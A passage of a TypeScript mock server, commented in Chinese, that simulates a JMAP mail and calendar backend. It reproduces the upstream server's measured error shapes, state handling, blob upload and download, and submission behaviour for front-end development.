        // 而本批已删的邮箱在循环里还没被移出 mailboxes——要模拟真机，就得先看剩下的树。
        const hasChild = mailboxes.some((x) => x.parentId === id && !destroyed.includes(x.id))
        if (hasChild) {
          notDestroyed[id] = { type: 'mailboxHasChild', description: 'Mailbox has at least one children.' }
          continue
        }
        // 【实测 0.16.26】非空邮箱同样删不掉：`notDestroyed:{id:{type:"mailboxHasEmail",
        // description:"Mailbox is not empty."}}`。mock 以前是"删邮箱顺手把信也删了"，
        // 那等于替上游圆场：客户端据此写出的删除流程在真机上会整批失败。
        // 用 mailboxIdsOf：mock 的信是 MockEmail，`mailboxIds` 在 `.fields` 底下。
        // 第一版直接在顶层找，读到的永远是 undefined —— 守卫于是从不触发，
        // 把一次真机上必被拒的删除在本地演成了成功（真机闸一跑就露馅了）。
        const stillHasMail = emails.some((e) => mailboxIdsOf(e)[id] === true)
        if (stillHasMail) {
          notDestroyed[id] = { type: 'mailboxHasEmail', description: 'Mailbox is not empty.' }
          continue
        }
        destroyed.push(id)
      }
      if (destroyed.length > 0) {
        const gone = new Set(destroyed)
        for (let i = mailboxes.length - 1; i >= 0; i -= 1) if (gone.has(mailboxes[i].id)) mailboxes.splice(i, 1)
        mailboxesState = nextState()
      }
      return { accountId, oldState: mailboxesState, newState: mailboxesState, created, updated, notUpdated, destroyed, notCreated, notDestroyed }
    }
    case 'Email/query': {
      return queryEmails(args)
    }
    case 'Email/queryChanges': {
      const res = queryEmails(args) as { ids: Id[]; queryState: string }
      return { accountId, oldQueryState: String(args.sinceQueryState ?? ''), newQueryState: res.queryState, removed: [], added: [], updated: [] }
    }
    case 'Email/get': {
      // ids:null 按规范是「该账号全部」，mock 也一样，别演成「空列表」那种宽容
      const ids = (args.ids as Id[] | null) ?? emails.map((e) => e.id)
      const props = (args.properties as string[] | undefined) ?? DEFAULT_EMAIL_PROPS
      const list: Record<string, unknown>[] = []
      const notFound: Id[] = []
      for (const id of ids) {
        const e = alive(id)
        if (!e) {
          notFound.push(id)
          continue
        }
        // 【实测⑤】fetchBodyValues / maxBodyValueBytes 一律不理：真机三种取法都回空 map，
        // 这里再按参数给值就是替服务器说谎。属性集合照客户端请求的回，bodyValues 恒为 {}。
        list.push(emailJson(e, props))
      }
      return { accountId, using: args.using ?? [], state: emailState, list, notFound }
    }
    case 'Email/changes': {
      return changesOf(accountId, args, emailState, emails.map((e) => e.id))
    }
    case 'Email/set': {
      return setEmail(args, accountId, batch)
    }
    case 'Thread/get': {
      const ids = (args.ids as Id[] | null) ?? []
      const list: Record<string, unknown>[] = []
      const notFound: Id[] = []
      for (const id of ids) {
        const group = emails
          .filter((e) => threadIdOf(e) === id)
          .sort((a, b) => Date.parse(receivedAtOf(a)) - Date.parse(receivedAtOf(b)))
        if (group.length === 0) notFound.push(id)
        else list.push({ id, emailIds: group.map((e) => e.id) })
      }
      return { accountId, state: emailState, list, notFound }
    }
    case 'Thread/changes': {
      return { accountId, oldState: emailState, newState: emailState, created: [], updated: [], destroyed: [] }
    }
    case 'Identity/get': {
      // 与真上游一致：主地址之外，每个别名也是一个 Identity（否则「用别名发信」在 mock 里练不到）。
      return {
        accountId,
        state: mailboxesState,
        list: [
          { id: 'id-default', name: people.me.name, email: people.me.email, replyTo: [], textSignature: '<p>张伟 · NexAdmin</p>', htmlSignature: true },
          { id: 'id-alias', name: people.me.name, email: 'zhangwei.alias@nexmail.dev', replyTo: [], textSignature: '', htmlSignature: false },
        ],
        notFound: [],
      }
    }
    case 'VacationResponse/get': {
      return { accountId, state: mailboxesState, list: [vacation] }
    }
    case 'Calendar/get': {
      return {
        accountId,
        state: 'cal',
        list: [
          { id: CALENDAR_ID, name: '默认日历', description: null, color: null, isDefault: true, isVisible: true, isSubscribed: true },
          // 第二个日历：实测 `Calendar/set.create` 可建多个、`Calendar/get` 会列出全部，
          // mock 备一个，让"多日历选择"这条路径在本地可练
          { id: 'cal-work', name: '工作日历', description: null, color: null, isDefault: false, isVisible: true, isSubscribed: true },
        ],
        notFound: [],
      }
    }
    case 'CalendarEvent/query': {
      const filter = (args.filter ?? {}) as Record<string, unknown>
      const after = typeof filter.after === 'string' ? Date.parse(filter.after) : Number.NEGATIVE_INFINITY
      const before = typeof filter.before === 'string' ? Date.parse(filter.before) : Number.POSITIVE_INFINITY
      const ids = calendarEvents
        .filter((e) => {
          const t = Date.parse(String(e.start ?? ''))
          return !Number.isNaN(t) && t >= after && t <= before
        })
        .map((e) => String(e.id))
      return { accountId, queryState: 'cal', canCalculateChanges: false, position: 0, ids }
    }
    case 'CalendarEvent/get': {
      const ids = Array.isArray(args.ids) ? (args.ids as string[]) : null
      const list = calendarEvents.filter((e) => (ids ? ids.includes(String(e.id)) : true))
      return { accountId, state: 'cal', list, notFound: [] }
    }
    case 'CalendarEvent/set': {
      const create = (args.create ?? {}) as Record<string, Record<string, unknown>>
      const created: Record<string, unknown> = {}
      const notCreated: Record<string, unknown> = {}
      for (const [alias, body] of Object.entries(create)) {
        // 复数的 recurrenceRules 在真机上会被拒；mock 照演，别让本地练出假支持
        if (body.recurrenceRules !== undefined) {
          notCreated[alias] = { type: 'invalidProperties', description: 'Invalid property.', properties: ['recurrenceRules'] }
          continue
        }
        const id = `ce-${(calendarSeq += 1)}`
        calendarEvents.push({ ...body, id, uid: `uid-${calendarSeq}` })
        created[alias] = { id }
      }
      // update / destroy 都已在真机验过（2026-10-21）；判据与项目统一口径一致：
      // 成功键里必须有目标 id，值 null 也算成功。
      const updated: Record<string, unknown> = {}
      const notUpdated: Record<string, unknown> = {}
      for (const [id, patch] of Object.entries((args.update ?? {}) as Record<string, Record<string, unknown>>)) {
        const idx = calendarEvents.findIndex((e) => String(e.id) === id)
        if (idx < 0) {
          notUpdated[id] = { type: 'notFound' }
          continue
        }
        calendarEvents[idx] = { ...calendarEvents[idx], ...patch }
        updated[id] = null
      }
      const destroyed: string[] = []
      const notDestroyed: Record<string, unknown> = {}
      for (const id of ((args.destroy ?? []) as string[])) {
        const idx = calendarEvents.findIndex((e) => String(e.id) === id)
        if (idx < 0) {
          notDestroyed[id] = { type: 'notFound' }
          continue
        }
        calendarEvents.splice(idx, 1)
        destroyed.push(id)
      }
      return { accountId, created, notCreated, updated, notUpdated, destroyed, notDestroyed }
    }
    case 'VacationResponse/set': {
      const create = args.create as Record<string, Partial<VacationResponse>> | undefined
      const update = args.update as Record<string, Partial<VacationResponse>> | undefined
      const created: Record<string, unknown> = {}
      if (create) {
        for (const [cid, body] of Object.entries(create)) {
          vacation = { ...vacation, ...body, id: 'singleton' }
          created[cid] = { id: 'singleton' }
        }
      }
      const updated: Record<string, unknown> = {}
      const notUpdated: Record<string, unknown> = {}
      if (update) {
        for (const [id, body] of Object.entries(update)) {
          if (id !== vacation.id) {
            // 实测：对象级的错不会让方法失败，而是躺在 notUpdated 里按那个 id 键。
            // 之前这里是 `continue`——写错 id 的客户端在 mock 下静默“成功”，真机才知道没写进去。
            notUpdated[id] = { type: 'notFound' }
            continue
          }
          vacation = { ...vacation, ...body }
          // 实测成功形态：`updated:{singleton:null}`——值是 null 而不是对象。
          // mock 若这里给 true，前端「按键判定」的写法在开发态就练不到（真机上一片成功会被读成失败）。
          updated[id] = null
        }
      }
      return { accountId, oldState: mailboxesState, newState: nextState(), created, updated, destroyed: [], notCreated: {}, notUpdated, notDestroyed: {} }
    }
    case 'EmailSubmission/get': {
      return submissionGet(args, accountId)
    }
    case 'EmailSubmission/set': {
      return submissionSet(args, accountId, batch)
    }
    case 'Core/echo': {
      return args
    }
    default:
      return methodError('serverError')
  }
}

function refreshCounters() {
  for (const mb of mailboxes) {
    const inBox = emails.filter((e) => mailboxIdsOf(e)[mb.id])
    mb.totalEmails = inBox.length
    mb.unreadEmails = inBox.filter((e) => !hasKeyword(keywordsOf(e), KW_SEEN)).length
    const threads = new Set(inBox.map(threadIdOf))
    mb.totalThreads = threads.size
    mb.unreadThreads = new Set(inBox.filter((e) => !hasKeyword(keywordsOf(e), KW_SEEN)).map(threadIdOf)).size
  }
}

function queryEmails(args: Record<string, unknown>) {
  const filter = (args.filter ?? {}) as Record<string, unknown>
  const position = Number(args.position ?? 0)
  const limit = Number(args.limit ?? 20)
  const collapse = args.collapseThreads !== false

  // 实测：这些条件名 Stalwart 一个都不认，直接回方法层 `unsupportedFilter`（整条 query 没结果）。
  // 写成「不认识就当没写」的宽容 mock 会让 bug 一路活到真机，所以这里照服务器一样拒。
  for (const bad of ['unseen', 'flagged', 'attached', 'isUnread', 'keywords', 'NOT']) {
    if (filter[bad] !== undefined) throw new UnsupportedFilterError(bad)
  }

  let list = emails.filter((e) => (filter.inMailbox ? !!mailboxIdsOf(e)[String(filter.inMailbox)] : true))
  if (Array.isArray(filter.inMailboxOtherThan)) {
    const skip = new Set(filter.inMailboxOtherThan.map(String))
    list = list.filter((e) => !Object.keys(mailboxIdsOf(e)).some((k) => skip.has(k)))
  }
  const wantKeyword = typeof filter.hasKeyword === 'string' ? filter.hasKeyword : null
  if (wantKeyword !== null) list = list.filter((e) => hasKeyword(keywordsOf(e), wantKeyword))
  const missKeyword = typeof filter.notKeyword === 'string' ? filter.notKeyword : null
  if (missKeyword !== null) list = list.filter((e) => !hasKeyword(keywordsOf(e), missKeyword))
  if (filter.hasAttachment === true) list = list.filter((e) => e.attachmentParts.length > 0)
  if (filter.hasAttachment === false) list = list.filter((e) => e.attachmentParts.length === 0)
  if (filter.inThread) list = list.filter((e) => threadIdOf(e) === String(filter.inThread))
  const kw = String(filter.text ?? filter.body ?? filter.subject ?? '').trim().toLowerCase()
  if (kw) {
    // 真机搜的是正文全文（不是 preview 那一截），所以这里也从 blob 里把正文取出来比
    list = list.filter((e) => `${String(e.fields.subject ?? '')} ${bodySearchText(e.structure, blobStore)}`.toLowerCase().includes(kw))
  }
  if (filter.from) {
    const f = String(filter.from).toLowerCase()
    list = list.filter((e) => ((e.fields.from as EmailAddress[] | undefined) ?? []).some((a) => `${a.name ?? ''} ${a.email ?? ''}`.toLowerCase().includes(f)))
  }
  if (filter.to) {
    const f = String(filter.to).toLowerCase()
    list = list.filter((e) => ((e.fields.to as EmailAddress[] | undefined) ?? []).some((a) => `${a.name ?? ''} ${a.email ?? ''}`.toLowerCase().includes(f)))
  }
  if (filter.after) list = list.filter((e) => Date.parse(receivedAtOf(e)) >= Date.parse(String(filter.after)))
  if (filter.before) list = list.filter((e) => Date.parse(receivedAtOf(e)) <= Date.parse(String(filter.before)))

  list.sort((a, b) => Date.parse(receivedAtOf(b)) - Date.parse(receivedAtOf(a)))

  if (collapse) {
    const seen = new Set<string>()
    list = list.filter((e) => {
      const key = threadIdOf(e)
      if (seen.has(key)) return false
      seen.add(key)
      return true
    })
  }

  const total = list.length
  const page = list.slice(position, position + limit)
  return {
    accountId: String(args.accountId ?? ACCOUNT_ID),
    queryState: emailState,
    total,
    position,
    canCalculateUpdatesFromResult: false,
    ids: page.map((e) => e.id),
  }
}

const alive = (id: Id) => emails.find((e) => e.id === id)

function setEmail(args: Record<string, unknown>, accountId: Id, batch: Batch): Record<string, unknown> {
  const oldState = emailState
  // 【实测】ifInState 冲突是方法层 problem：`["error",{type:"stateMismatch"}]`
  const ifInState = args.ifInState as string | null | undefined
  if (ifInState && ifInState !== emailState) throw new StateMismatchError()

  const created: Record<string, unknown> = {}
  const updated: Record<string, unknown> = {}
  // 实测：对象级失败只能放 notUpdated/notCreated；放进 updated 就等于 mock 比真机宽松，
  // 前端「按 updated 的键判成功」的写法在开发态永远练不到真机那条路径。
  const notUpdated: Record<string, unknown> = {}
  const destroyed: Id[] = []
  const notCreated: Record<string, unknown> = {}
  // 实测：notDestroyed 是**按 id 的对象**（不是 id 数组）
  const notDestroyed: Record<string, unknown> = {}

  const create = args.create as Record<string, Record<string, unknown>> | undefined
  if (create) {
    for (const [cid, body] of Object.entries(create)) {
      // 【实测④】顶层给 blobId（整封 MIME 导入）被拒
      if (body.blobId !== undefined) {
        notCreated[cid] = { type: 'invalidProperties', description: 'Invalid property or value.', properties: ['blobId'] }
        continue
      }
      // 【实测①②③】部件的字段名、互斥键、blob 引用都在 structure.ts 里判
      const outcome = interpretBodyStructure(body.bodyStructure, body.bodyValues as BodyValueMap | undefined, blobStore)
      if (!outcome.ok && outcome.problem) {
        notCreated[cid] = outcome.problem
        continue
      }
      const id = `em-${genId().slice(-10)}`
      const at = new Date().toISOString()
      // 【实测⑥】部件编号由**服务器**重新分配（客户端写的 tp1/hp1 不回显），
      // 不编号的话读回来每个部件的 partId 都是 null，客户端 bodies.ts 就找不到 bodyValues 的兜底键，
      // mock 于是「比真机更难用」——那也是替服务器说话，只不过是假话。
      numberParts(outcome.structure)
      const wanted = Object.entries((body.mailboxIds as Record<string, boolean> | undefined) ?? {}).filter(([, on]) => on === true)
      // 未观测：create 不给 mailboxIds 时真机怎么拒（RFC 要求至少一个邮箱）。
      // mock 宽松地放进草稿箱，只在注释里记账，不假装这是实测。
      const mailboxIds = wanted.length > 0 ? Object.fromEntries(wanted) : { [MB.drafts]: true }
      const e: MockEmail = {
        id,
        boundary: newBoundary(),
        structure: outcome.structure,
        textBody: [],
        htmlBody: [],
        attachmentParts: [],
        fields: {
          mailboxIds,
          threadId: body.threadId ? String(body.threadId) : `th-${id}`,
          messageId: [`<${id}@nexmail.dev>`],
          inReplyTo: (body.inReplyTo as string[]) ?? [],
          references: (body.references as string[]) ?? [],
          from: (body.from as EmailAddress[]) ?? [people.me],
          to: (body.to as EmailAddress[]) ?? [],
          cc: (body.cc as EmailAddress[]) ?? [],
          bcc: (body.bcc as EmailAddress[]) ?? [],
          sender: [],
          replyTo: (body.replyTo as EmailAddress[]) ?? [],
          subject: String(body.subject ?? ''),
          receivedAt: at,
          sentAt: String(body.sentAt ?? at),
          keywords: storedKeywords(body.keywords as Record<string, boolean | null | undefined>),
        },
      }
      emails = [finalize(e), ...emails]
      // 同批次里后一个方法调用可以用 `#cid` 引用这个新建对象（EmailSubmission/set 就这么引用草稿）
      batch[cid] = id
      // 【实测①】就算正文被整段忽略，create 也是**成功**的，created 里只有 id
      created[cid] = { id }
    }
  }

  const update = args.update as Record<string, Record<string, unknown>> | undefined
  if (update) {
    for (const [id, patch] of Object.entries(update)) {
      const e = alive(id)
      if (!e) {
        notUpdated[id] = { type: 'notFound' }
        continue
      }
      // 【实测 A11】补丁里只要有一个改不动的键，**整条 update 都不落**（不是半写：
      // subject+keywords 混发时实测两个都没进去），失败按对象级 invalidProperties 记。
      const blocked = UPDATE_BLOCKED.find((k) => patch[k] !== undefined)
      if (blocked) {
        notUpdated[id] = { type: 'invalidProperties', description: 'Invalid property or value.', properties: [blocked] }
        continue
      }
      if (patch.keywords) {
        // 实测：Stalwart 对 keywords 是**整体替换**（发半张表就把其余关键字抹掉），
        // 并且落库成 `$xxx` 形式。之前这里演的是合并语义，于是「点已读顺手取消标星」
        // 这种真机行为在 mock 下永远测不出来——现在照服务器改。
        e.fields.keywords = storedKeywords(patch.keywords as Record<string, boolean | null>)
      }
      if (patch.mailboxIds) {
        const wanted = patch.mailboxIds as Record<string, boolean>
        // 同样是整体替换，且实测 `{a:false,b:true}` 的结果是 `{b:true}`：false 不留在表里
        e.fields.mailboxIds = Object.fromEntries(Object.entries(wanted).filter(([, on]) => on === true))
      }
      // 走到这里说明补丁只有 keywords / mailboxIds（其余的上面已经整条拒掉了），实测这两个可以同批一起写。
      updated[id] = null
    }
  }

  const destroy = args.destroy as Id[] | undefined
  if (destroy?.length) {
    for (const id of destroy) {
      if (!alive(id)) {
        notDestroyed[id] = { type: 'notFound' }
        continue
      }
      emails = emails.filter((e) => e.id !== id)
      destroyed.push(id)
    }
  }

  if (Object.keys(created).length || Object.keys(updated).length || destroyed.length) emailState = nextState()
  return {
    accountId,
    oldState,
    newState: emailState,
    created,
    updated,
    destroyed,
    notCreated,
    notUpdated,
    notDestroyed,
  }
}

/* ---------------------------- EmailSubmission ---------------------------- */

interface Submission {
  id: Id
  emailId: Id
  identityId: Id
  threadId: Id | null
  queueId: string
  sendAt: string
  status: string
  undoStatus: string
  deliveryStatus: Record<string, Record<string, string>>
}

const submissions: Submission[] = []

/** 本域地址（【编造】按 mock 里的 @nexmail.dev 判；真机的投递结果以真机为准） */
const LOCAL_DOMAINS = ['nexmail.dev']

/**
 * ⑪ 投递状态。
 * 【编造规则】mock 用一条自定的规则演：@nexmail.dev 的收件人投成功，外部域一律 550。
 * 真机能不能投出去取决于 DNS/MX/网络，绝不要把这条当契约。
 * 【实测】形状照真机：`{"<收件人地址>":{"delivered":"no","smtpReply":"550 5.1.2 Mailbox does not exist.","displayed":"unknown"}}`，
 * 成功侧是 `{"delivered":"yes","displayed":"unknown"}`；`delivered` 是 yes/no 这种词，不是布尔。
 */
function fakeDeliveryStatus(e: MockEmail): Record<string, Record<string, string>> {
  const recipients = [...((e.fields.to as EmailAddress[] | undefined) ?? []), ...((e.fields.cc as EmailAddress[] | undefined) ?? []), ...((e.fields.bcc as EmailAddress[] | undefined) ?? [])]
  const out: Record<string, Record<string, string>> = {}
  for (const addr of recipients) {
    const email = (addr.email ?? '').trim().toLowerCase()
    if (!email) continue
    const domain = email.split('@')[1] ?? ''
    out[email] = LOCAL_DOMAINS.includes(domain)
      ? { delivered: 'yes', displayed: 'unknown' }
      : { delivered: 'no', smtpReply: '550 5.1.2 Mailbox does not exist.', displayed: 'unknown' }
  }
  return out
}

/**
 * ⑩ 提交。
 * 【实测】`EmailSubmission/set.create` **不接受任何级联字段**：`onSuccessUpdateEmail` /
 * `onSuccessDestroyEmail`（无论放在方法参数还是放在 create 条目里）一律
 * `notCreated:{"<别名>":{"type":"invalidProperties","description":"Field could not be set.","properties":["onSuccessUpdateEmail"]}}`。
 * 只给 `{identityId, emailId}` 才成功，而且**草稿不会自动离开 Drafts**（移动要客户端自己补一次 Email/set.update）。
 * 这与「Email/set 的 onStateChange* 引用不存在的对象时静默忽略」是两回事，别混。
 */
function submissionSet(args: Record<string, unknown>, accountId: Id, batch: Batch): Record<string, unknown> {
  const oldState = submissionState
  const created: Record<string, unknown> = {}
  const notCreated: Record<string, unknown> = {}
  const create = args.create as Record<string, Record<string, unknown>> | undefined
  const CASCADE = ['onSuccessUpdateEmail', 'onSuccessDestroyEmail']
  const methodLevel = CASCADE.filter((k) => args[k] !== undefined)

  for (const [cid, body] of Object.entries(create ?? {})) {
    const rejected = [...methodLevel, ...CASCADE.filter((k) => body[k] !== undefined)]
    if (rejected.length > 0) {
      notCreated[cid] = { type: 'invalidProperties', description: 'Field could not be set.', properties: rejected }
      continue
    }
    const refValue = typeof body.emailId === 'string' ? body.emailId : null
    if (!refValue) {
      // 【推断】缺/类型不对的 emailId：真机同样按 invalidProperties 拒（properties 指到那个字段）
      notCreated[cid] = { type: 'invalidProperties', description: 'Field could not be set.', properties: ['emailId'] }
      continue
    }
    // `#别名` 只在同一批次里解析（和真机一致）；真实 id 直接查
    const draftId = refValue.startsWith('#') ? batch[refValue.slice(1)] : refValue
    const draft = draftId ? alive(draftId) : undefined
    if (!draft) {
      // 【推断】引用不存在的邮件：真机的具体 type 没钉死，这里同样按 invalidProperties 拒
      notCreated[cid] = { type: 'invalidProperties', description: 'Field could not be set.', properties: ['emailId'] }
      continue
    }
    const identityId = typeof body.identityId === 'string' ? body.identityId : ''
    if (!identityId) {
      // 【推断】没有 identity：真机文案未观测，形状与上面同一条路径
      notCreated[cid] = { type: 'invalidProperties', description: 'Field could not be set.', properties: ['identityId'] }
      continue
    }
    const sendAt = new Date().toISOString()
    const id = `sub-${genId().slice(-10)}`
    submissions.unshift({
      id,
      emailId: draft.id,
      identityId,
      threadId: threadIdOf(draft),
      queueId: `1${genId().slice(0, 6)}`,
      sendAt,
      status: 'pending',
      undoStatus: 'pending',
      deliveryStatus: fakeDeliveryStatus(draft),
    })
    // 【实测⑩】created 值：{id, sendAt, undoStatus:"pending"}
    created[cid] = { id, sendAt, undoStatus: 'pending' }
    // 【实测⑩】这里**故意不动**草稿的 mailboxIds：真机提交后草稿仍留在 Drafts
    //（实测 Sent 邮箱 totalEmails 仍是 0）。所以客户端必须自己补一次 Email/set.update 移动。
  }

  if (Object.keys(created).length) submissionState = nextState()
  return { accountId, oldState, newState: submissionState, created, updated: {}, destroyed: [], notCreated, notUpdated: {}, notDestroyed: {} }
}

/** ⑪ EmailSubmission/get：要能回 deliveryStatus（形状见 fakeDeliveryStatus 的注释） */
function submissionGet(args: Record<string, unknown>, accountId: Id): Record<string, unknown> {
  const props = (args.properties as string[] | undefined) ?? ['id', 'emailId', 'identityId', 'threadId', 'queueId', 'sendAt', 'status', 'undoStatus', 'deliveryStatus', 'deliveryTime']
  const ids = (args.ids as Id[] | null) ?? submissions.map((s) => s.id)
  const list: Record<string, unknown>[] = []
  const notFound: Id[] = []
  for (const id of ids) {
    const s = submissions.find((x) => x.id === id)
    if (!s) {
      notFound.push(id)
      continue
    }
    const all = { ...s, deliveryTime: null } as unknown as Record<string, unknown>
    const o: Record<string, unknown> = { id: s.id }
    for (const p of props) if (p in all) o[p] = all[p]
    list.push(o)
  }
  return { accountId, state: submissionState, list, notFound: notFound.length ? notFound : [] }
}

/* ------------------------------ mock 注册 ------------------------------ */

/** 读一段上传体：客户端发的是裸 Blob/File（见 api.ts 的 uploadBlob） */
async function bytesFromUpload(body: unknown): Promise<Uint8Array> {
  if (typeof body === 'string') return encoder.encode(body)
  if (body instanceof Blob) return new Uint8Array(await body.arrayBuffer())
  if (body && typeof body === 'object' && 'size' in body) {
    // 【编造】只有大小时给这么长的零字节，只为让 size/blobId 是真的
    return fillerBytes(Number((body as { size?: number }).size ?? 1024))
  }
  return new Uint8Array(0)
}

defineMock([
  {
    method: 'GET',
    // 固定路径必须先于 :id 注册
    url: '/mail/session',
    handler: () => ({
      username: people.me.email,
      // 全部指向本站代理；不含 eventSourceUrl（一期无推送）
      apiUrl: `${BASE}/mail/jmap`,
      // 代理按部署配置补的主机名（第三方客户端配置页用），mock 给同源形状
      imapHost: 'mail.nexmail.dev',
      smtpHost: 'mail.nexmail.dev',
      // 代理自己的单附件上限（mail.max_attachment_mb=25）：撰写框靠它做上传前拦截
      maxAttachmentBytes: 25 * 1024 * 1024,
      uploadUrl: `${BASE}/mail/blob/{accountId}`,
      // 与后端代理改写的形状保持一致（internal/mail/jmap/jmap.go 的 ProxyDownloadURL）：
      // type 里带斜杠，只能放 query，否则前端展开出来的地址与真代理路由对不上，mock 就永远测不到真实形状。
      downloadUrl: `${BASE}/mail/blob/{accountId}/{blobId}?type={type}&name={name}`,
      capabilities: {
        'urn:ietf:params:jmap:core': { maxSize: 20_971_520, maxConcurrentUploads: 4, maxUploadSize: 20_971_520, maxCallsInRequest: 16, maxObjectsInGet: 256, maxObjectsInSet: 128 },
        'urn:ietf:params:jmap:mail': {},
        'urn:ietf:params:jmap:submission': { maxSendSize: 20_971_520, supportedEmailExtensions: [] },
        'urn:ietf:params:jmap:vacationresponse': {},
        'urn:ietf:params:jmap:calendars': {},
      },
      accounts: {
        [ACCOUNT_ID]: {
          id: ACCOUNT_ID,
          name: people.me.email,
          isPersonal: true,
          isDelegated: false,
          quota: 5 * 1024 * 1024 * 1024,
          accountCapabilities: { 'urn:ietf:params:jmap:mail': {}, 'urn:ietf:params:jmap:submission': {}, 'urn:ietf:params:jmap:vacationresponse': {}, 'urn:ietf:params:jmap:calendars': {} },
        },
      },
      primaryAccounts: {
        'urn:ietf:params:jmap:mail': ACCOUNT_ID,
        'urn:ietf:params:jmap:submission': ACCOUNT_ID,
        'urn:ietf:params:jmap:vacationresponse': ACCOUNT_ID,
        'urn:ietf:params:jmap:calendars': ACCOUNT_ID,
      },
      state: mailboxesState,
    }),
  },
  {
    method: 'GET',
    url: '/mail/accounts',
    handler: () => [
      {
        // 故意把「没开通的行」排在第一位：页面必须跳过它去用第二条，
        // 否则 firstUsableAccount 这条分支在开发态根本练不到（后端 View 的 provisioned 就是白名单判据）。
        id: '1880000000000000102',
        email: 'newbie@nexmail.dev',
        stalwartAccountId: '',
        provisioned: false,
        displayName: '还没开通的同事',
        quotaMb: 5120,
        status: '1',
      },
      {
        id: '1880000000000000101',
        email: people.me.email,
        // 字段名照后端 View（dto.go 的 stalwartAccountId）：实测上游账号对象 id 就是它的 JMAP accountId
        stalwartAccountId: ACCOUNT_ID,
        provisioned: true,
        displayName: people.me.name ?? '',
        quotaMb: 5120,
        status: '1',
      },
    ],
  },
  {
    method: 'GET',
    // 收件人补全走邮箱台账，不走后台用户表；与真实契约同形状
    // （只有 email/displayName，没有用户 id、没有凭据）。
    url: '/mail/recipients',
    handler: ({ query }) => {
      const kw = String(query.keyword ?? '').toLowerCase()
      const limit = Number(query.limit) > 0 ? Number(query.limit) : 20
      return (['me', 'li', 'wang', 'qa'] as const)
        .map((k) => people[k])
        .filter((p) => !kw || (p.email ?? '').toLowerCase().includes(kw) || (p.name ?? '').toLowerCase().includes(kw))
        .slice(0, limit)
        .map((p) => ({ email: p.email, displayName: p.name ?? '' }))
    },
  },
  {
    method: 'POST',
    url: '/mail/jmap',
    handler: ({ body }) => {
      const req = body as JmapRequest
      if (!req?.methodCalls?.length) return mockError(400, 'empty methodCalls')
      // 与真代理同规（internal/mail/jmap/rewrite.go 的 ParseRequest + handlers.go 的 resolveAll）：
      // 管理面对象从数据面一律 403；每个方法调用都必须带 accountId，且必须同属一把凭据。
      // mock 不拦这两条，前端就会写出线上被拒的请求，mock 也就失去了意义。
      if ((req.using ?? []).some((u) => String(u).toLowerCase().startsWith('urn:stalwart:'))) {
        return mockError(403, 'forbidden management urn')
      }
      for (const [method, args] of req.methodCalls) {
        const name = String(method ?? '')
        if (name.toLowerCase().startsWith('x:')) return mockError(403, 'forbidden management method')
        if (!args || typeof (args as { accountId?: unknown }).accountId !== 'string') {
          return mockError(400, 'accountId is required for every method call')
        }
        if ((args as { accountId: string }).accountId !== ACCOUNT_ID) {
          return mockError(403, 'forbidden account')
        }
      }
      const batch: Batch = {}
      const methodResponses = req.methodCalls.map(([method, args, callId]) => {
        try {
          return [method, dispatch(method, args ?? {}, batch), callId]
        } catch (e) {
          // 与真机一致：不认识的筛选条件回方法层 unsupportedFilter，而不是把结果悄悄清空
          if (e instanceof UnsupportedFilterError) return [method, { type: 'unsupportedFilter', description: e.filterName }, callId]
          // 【实测】ifInState 冲突同样是方法层 problem，type 就是 stateMismatch
          if (e instanceof StateMismatchError) return [method, { type: 'stateMismatch' }, callId]
          // 【实测】sinceState 传 null 或乱填 token → 方法层 invalidArguments + description
          if (e instanceof InvalidArgumentsError) return [method, { type: 'invalidArguments', description: e.message }, callId]
          return [method, { type: 'serverError', detail: e instanceof Error ? e.message : String(e) }, callId]
        }
      })
      // 原样 JMAP 响应：不套 {code,data}，由 handler 返回后由 adapter 包一层，
      // 前端拦截器再把 data 解出来，得到与真实代理一致的形状。
      const res: JmapResponse = { methodResponses: methodResponses as JmapResponse['methodResponses'], sessionId: ACCOUNT_ID, createdIds: {}, accountSessionState: {} }
      return res
    },
  },
  {
    method: 'POST',
    url: '/mail/blob/:accountId',
    handler: async ({ params, body, query }) => {
      if (params.accountId !== ACCOUNT_ID) return mockError(403, 'forbidden blob account')
      const bytes = await bytesFromUpload(body)
      const type = String(query.type || 'application/octet-stream')
      const name = String(query.name || 'attachment')
      const blobId = blobStore.put(bytes, type, name)
      // 真实代理按 query 收 type/name（见 internal/mail/jmap/handlers.go），mock 照同样形状回。
      // 【未观测】真机的上传响应是否带 size/name 没钉死；客户端要读 size（附件行显示与 bodyStructure 上报），
      // 所以这里给**真实字节数**而不是让调用点拿到 undefined。
      return { blobId, size: bytes.length, type, name }
    },
  },
  {
    method: 'GET',
    // ⑨ download：必须返回真的 Blob。
    // 阅读区与引用块的正文就是这么来的（实测 bodyValues 恒空，正文只能按部件 blobId 下载）；
    // adapter 返回 JSON 对象时 `data instanceof Blob` 不成立，mock 模式就没有正文。
    // 走的是 session 自报的 downloadUrl 模板，所以形状与真代理一致。
    url: '/mail/blob/:accountId/:blobId',
    handler: ({ params, query }) => {
      if (params.accountId !== ACCOUNT_ID) return mockError(403, 'forbidden blob account')
      const rec = blobMap.get(params.blobId)
      // 未知 blobId：真机是 404，客户端会把它当「这一侧没正文」继续渲染头部
      if (!rec) return mockError(404, 'blob not found')
      const mime = String(query.type || rec.type || 'application/octet-stream')
      // 复制一份再包：Blob 要的是 ArrayBuffer 上的视图（TS 的 typed-array 泛型），
      // 也让返回的 Blob 与 mock 内部存储彻底脱钩，调用方怎么读都不影响服务器状态。
      const copy = new Uint8Array(rec.bytes.length)
      copy.set(rec.bytes)
      return new Blob([copy], { type: mime })
    },
  },
  {
    method: 'POST',
    url: '/maildomains/:id/check',
    handler: ({ params }) => {
      const dom = `partner-${params.id.slice(-3)}.example`
      // 形状严格照 internal/mail/dnscheck.Item：kind 大写、found 是布尔、records 是实际记录、hint 是字符串。
      // 原先这里自造了 pass 字段、把 found 当字符串，mock 全绿但接真后端会 TypeError。
      const items = [
        { kind: "MX", host: dom, expect: "至少一条 MX 记录，如 10 mail." + dom, found: true, records: ["10 mail." + dom], hint: "" },
        { kind: "SPF", host: dom, expect: "一条 TXT：v=spf1 …", found: true, records: ["v=spf1 ip4.203.0.113.7 -all"], hint: "" },
        {
          kind: "DKIM",
          host: "mx._domainkey." + dom,
          expect: "TXT：v=DKIM1; k=rsa; p=<公钥>",
          found: false,
          records: [],
          hint: "未查到 DKIM TXT。请在 mx._domainkey 添加控制台导出的公钥记录。",
        },
        {
          kind: "DMARC",
          host: "_dmarc." + dom,
          expect: "TXT：v=DMARC1; p=none|quarantine|reject; rua=mailto:…",
          found: false,
          records: [],
          hint: "缺 DMARC，出站域名容易被伪造。先以 p=none 观察一周再收紧。",
        },
